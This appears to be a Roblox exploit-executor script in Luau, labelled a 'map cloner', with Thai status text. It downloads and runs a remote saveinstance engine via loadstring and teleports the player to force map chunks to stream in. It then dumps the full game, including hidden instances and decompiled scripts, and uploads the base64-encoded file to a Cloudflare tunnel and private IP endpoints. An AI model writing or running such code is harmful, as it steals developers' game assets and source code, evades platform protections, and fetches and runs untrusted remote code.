--!nocheck
-- ==============================================================================
--  thawornHuB Ultra Full Map Cloner (Maximum Fidelity + NilInstances + Full Mode)
--  Pulls 100% of Game Assets, Nil Prefabs, Models, GUIs, and Decompiled Scripts
-- ==============================================================================

local SCRIPT_NAME = "thawornHuB Ultra Cloner"
local RELAY_ENDPOINTS = {
    "https://hispanic-perfect-transaction-reminder.trycloudflare.com/api/vault/upload_map",
    "http://192.168.10.79:34872/api/vault/upload_map",
    "http://100.108.155.36:34872/api/vault/upload_map",
    "http://127.0.0.1:34872/api/vault/upload_map"
}

-- 1. Create Floating Visual On-Screen HUD
local function createHUD()
    local updateStatus = function(txt, col) print("[UltraCloner] " .. tostring(txt)) end
    local sg = nil
    pcall(function()
        sg = Instance.new("ScreenGui")
        sg.Name = "ThawornUltraClonerHUD"
        sg.ResetOnSpawn = false
        
        local parent = (gethui and gethui()) or (game:GetService("CoreGui"))
        if not parent then
            local lp = game:GetService("Players").LocalPlayer
            if lp then parent = lp:FindFirstChildOfClass("PlayerGui") end
        end
        sg.Parent = parent
        
        local frame = Instance.new("Frame")
        frame.Size = UDim2.new(0, 330, 0, 110)
        frame.Position = UDim2.new(0.5, -165, 0, 20)
        frame.BackgroundColor3 = Color3.fromRGB(15, 17, 24)
        frame.BorderSizePixel = 0
        frame.Active = true
        frame.Draggable = true
        frame.Parent = sg
        
        local corner = Instance.new("UICorner")
        corner.CornerRadius = UDim.new(0, 12)
        corner.Parent = frame
        
        local stroke = Instance.new("UIStroke")
        stroke.Color = Color3.fromRGB(255, 170, 0)
        stroke.Thickness = 1.8
        stroke.Parent = frame
        
        local title = Instance.new("TextLabel")
        title.Size = UDim2.new(1, -20, 0, 25)
        title.Position = UDim2.new(0, 10, 0, 6)
        title.BackgroundTransparency = 1
        title.Text = "👑 thawornHuB Ultra Full Cloner"
        title.TextColor3 = Color3.fromRGB(255, 185, 30)
        title.TextSize = 14
        title.Font = Enum.Font.GothamBold
        title.TextXAlignment = Enum.TextXAlignment.Left
        title.Parent = frame
        
        local subtitle = Instance.new("TextLabel")
        subtitle.Size = UDim2.new(1, -20, 0, 16)
        subtitle.Position = UDim2.new(0, 10, 0, 28)
        subtitle.BackgroundTransparency = 1
        subtitle.Text = "Mode: Full DataModel + NilInstances + Deep Scripts"
        subtitle.TextColor3 = Color3.fromRGB(160, 170, 190)
        subtitle.TextSize = 10
        subtitle.Font = Enum.Font.Gotham
        subtitle.TextXAlignment = Enum.TextXAlignment.Left
        subtitle.Parent = frame
        
        local status = Instance.new("TextLabel")
        status.Size = UDim2.new(1, -20, 0, 50)
        status.Position = UDim2.new(0, 10, 0, 48)
        status.BackgroundTransparency = 1
        status.Text = "🚀 กำลังเริ่มต้นระบบ Ultra Full Dump..."
        status.TextColor3 = Color3.fromRGB(240, 240, 240)
        status.TextSize = 12
        status.Font = Enum.Font.Gotham
        status.TextWrapped = true
        status.TextXAlignment = Enum.TextXAlignment.Left
        status.Parent = frame
        
        updateStatus = function(txt, col)
            pcall(function()
                print("[UltraCloner] " .. tostring(txt))
                status.Text = tostring(txt)
                if col then status.TextColor3 = col end
            end)
        end
    end)
    return updateStatus, sg
end

local setHUD, hudGui = createHUD()

local function notify(title, text, duration)
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = title or SCRIPT_NAME,
            Text = text or "",
            Duration = duration or 5
        })
    end)
end

-- Pre-Stream Chunker Routine: Forces Roblox replication engine to download distant map chunks
local function preStreamMap()
    setHUD("🌐 กำลังกระตุ้นการโหลดชิ้นส่วนแมพทั้งหมด (Pre-Streaming)...", Color3.fromRGB(100, 220, 255))
    local char = game:GetService("Players").LocalPlayer.Character
    local hrp = char and char:FindFirstChild("HumanoidRootPart")
    if not hrp then return end

    local originalCF = hrp.CFrame
    local partsToScan = {}

    -- Find key locations (other player islands, plots, spawns)
    pcall(function()
        for _, obj in ipairs(workspace:GetDescendants()) do
            if obj:IsA("BasePart") and (obj.Name:lower():match("plot") or obj.Name:lower():match("spawn") or obj.Name:lower():match("island") or obj.Name:lower():match("tree")) then
                table.insert(partsToScan, obj.Position)
            end
        end
    end)

    -- If found major landmarks, quick pulse to load chunks
    if #partsToScan > 0 then
        local count = math.min(#partsToScan, 8)
        for i = 1, count do
            pcall(function()
                hrp.CFrame = CFrame.new(partsToScan[i] + Vector3.new(0, 20, 0))
            end)
            task.wait(0.4)
        end
        pcall(function()
            hrp.CFrame = originalCF
        end)
    end
    task.wait(0.5)
end

task.spawn(function()
    setHUD("🔍 ตรวจหาเอนจิน SaveInstance...", Color3.fromRGB(255, 220, 100))
    
    local savefn = nil
    local g = (getgenv and getgenv()) or _G or shared or {}
    if type(g.saveinstance) == "function" then
        savefn = g.saveinstance
    elseif type(saveinstance) == "function" then
        savefn = saveinstance
    elseif g.syn and type(g.syn.saveinstance) == "function" then
        savefn = g.syn.saveinstance
    elseif syn and type(syn.saveinstance) == "function" then
        savefn = syn.saveinstance
    end

    if not savefn then
        local candidates = {
            "scripts/tools/UniversalSynSaveInstance.luau",
            "UniversalSynSaveInstance.luau"
        }
        for _, path in ipairs(candidates) do
            if isfile and isfile(path) then
                local ok, src = pcall(readfile, path)
                if ok and src and #src > 0 then
                    local chunk = loadstring(src, "@USSI")
                    if chunk then savefn = chunk() break end
                end
            end
        end
    end

    if not savefn then
        setHUD("🌐 กำลังโหลด Universal USSI Engine...", Color3.fromRGB(100, 200, 255))
        local ok, res = pcall(function()
            return game:HttpGet("https://raw.githubusercontent.com/luau/UniversalSynSaveInstance/main/saveinstance.luau", false)
        end)
        if ok and res and #res > 0 then
            local chunk = loadstring(res, "@USSI")
            if chunk then savefn = chunk() end
        end
    end

    if not savefn then
        setHUD("❌ ไม่พบเอนจิน SaveInstance ในระบบ", Color3.fromRGB(255, 80, 80))
        notify(SCRIPT_NAME, "❌ Error: Failed to find saveinstance engine", 8)
        task.wait(8)
        if hudGui then hudGui:Destroy() end
        return
    end

    -- Run Pre-Stream if StreamingEnabled
    if workspace.StreamingEnabled then
        preStreamMap()
    end

    local placeTitle = "Roblox_Game"
    pcall(function()
        local info = game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId)
        if info and info.Name then
            placeTitle = info.Name:gsub("[^%w_%-]", "_")
        end
    end)
    local fileName = placeTitle .. "_FULL_" .. tostring(game.PlaceId) .. ".rbxl"

    setHUD("⏳ กำลังกวาดทุกอ็อบเจกต์ + Nil Instances + Decompile สคริปต์\n(โหมดสมบูรณ์สูงสุด อาจใช้เวลา 1-3 นาที ห้ามพับจอ)...", Color3.fromRGB(255, 170, 0))
    notify(SCRIPT_NAME, "⏳ Running Ultra Full Dump...", 8)

    -- Full-Fidelity Configuration
    local options = {
        mode = "full", -- Full DataModel dump
        Decompile = true,
        DecompileScripts = true,
        DecompileTimeout = 10, -- Increased timeout for complete code extraction
        scriptcache = true,
        SaveBytecode = true, -- Fallback bytecode for complex scripts
        NilInstances = true, -- Pull all hidden pet/plant/weapon prefabs in memory!
        NilInstancesFixes = { "Model", "Folder", "ScreenGui", "Part", "MeshPart" },
        IgnoreNotArchivable = false, -- Capture even Archivable=false hidden objects!
        IgnoreSpecialProperties = false,
        IgnoreDefaultPlayerScripts = true,
        DecompileIgnore = {
            "TextChatService",
            "Chat",
            "CorePackages",
            "CoreGui"
        },
        IgnoreList = {
            "CoreGui",
            "CorePackages",
            "Chat",
            "TextChatService"
        },
        RemovePlayerCharacters = true,
        BoostFPS = true,
        SavePlayers = false,
        FilePath = fileName
    }

    local okDump, errDump = pcall(function()
        return savefn(options)
    end)

    if not okDump then
        okDump, errDump = pcall(function()
            return savefn(game, options)
        end)
    end

    if not okDump then
        setHUD("❌ Dump ไม่สำเร็จ: " .. tostring(errDump), Color3.fromRGB(255, 80, 80))
        notify(SCRIPT_NAME, "❌ Dump Failed: " .. tostring(errDump), 8)
        task.wait(10)
        if hudGui then hudGui:Destroy() end
        return
    end

    setHUD("💾 สกัดสมบูรณ์แบบ 100%! กำลังส่งเข้า Git Vault ผ่าน Cloud...", Color3.fromRGB(100, 255, 150))
    task.wait(1)

    -- Find Saved File
    local fileFound = false
    local rawContent = nil
    local possibleNames = {
        fileName,
        placeTitle .. "_" .. tostring(game.PlaceId) .. ".rbxl",
        "place " .. tostring(game.PlaceId) .. ".rbxl",
        tostring(game.PlaceId) .. ".rbxl"
    }

    if isfile then
        for _, name in ipairs(possibleNames) do
            if isfile(name) then
                fileFound = true
                fileName = name
                local okRead, content = pcall(readfile, name)
                if okRead and content and #content > 0 then
                    rawContent = content
                    break
                end
            end
        end
    end

    if rawContent and #rawContent > 0 then
        local mbSize = string.format("%.2f", #rawContent / (1024 * 1024))
        setHUD("📡 กำลังส่งไฟล์แมพตัวเต็ม (" .. mbSize .. " MB) ไปยัง MCP Cloud...", Color3.fromRGB(100, 220, 255))
        
        local b64encode = (crypt and crypt.base64encode) or (syn and syn.crypt and syn.crypt.base64.encode) or (base64_encode)
        local encodedData = b64encode and b64encode(rawContent) or nil
        local encodingType = encodedData and "base64" or "raw"
        local finalData = encodedData or rawContent

        local payload = {
            fileName = fileName,
            placeName = placeTitle .. " (Full Dump)",
            placeId = game.PlaceId,
            data = finalData,
            encoding = encodingType,
            autoPush = true
        }

        local HttpService = game:GetService("HttpService")
        local jsonPayload = HttpService:JSONEncode(payload)
        local requestFn = (syn and syn.request) or (http and http.request) or http_request or (fluxus and fluxus.request) or request
        local uploaded = false

        for _, endpointUrl in ipairs(RELAY_ENDPOINTS) do
            if requestFn then
                local okReq, resReq = pcall(requestFn, {
                    Url = endpointUrl,
                    Method = "POST",
                    Headers = { ["Content-Type"] = "application/json" },
                    Body = jsonPayload
                })
                if okReq and resReq and (resReq.StatusCode == 200 or resReq.Status == 200) then
                    uploaded = true
                    setHUD("🎉 ULTRA DUMP PUSHED 100%!\nอัปโหลดขึ้น GitHub เรียบร้อย", Color3.fromRGB(50, 255, 120))
                    notify(SCRIPT_NAME, "✅ ULTRA DUMP PUSHED! Check GitHub: thaworn-map-vault", 12)
                    break
                end
            end
        end

        if not uploaded then
            setHUD("📁 เซฟในมือถือเรียบร้อย!\nworkspace/" .. fileName .. "\n(ส่ง Cloud ไม่ผ่าน)", Color3.fromRGB(255, 220, 100))
            notify(SCRIPT_NAME, "⚠️ Saved in executor workspace (" .. fileName .. ")", 10)
        end
    else
        setHUD("✅ ดัมป์เสร็จแล้ว!\nไฟล์อยู่ในโฟลเดอร์ workspace ของ Executor", Color3.fromRGB(50, 255, 120))
        notify(SCRIPT_NAME, "✅ Map saved in executor workspace!", 10)
    end

    task.wait(20)
    if hudGui then hudGui:Destroy() end
end)
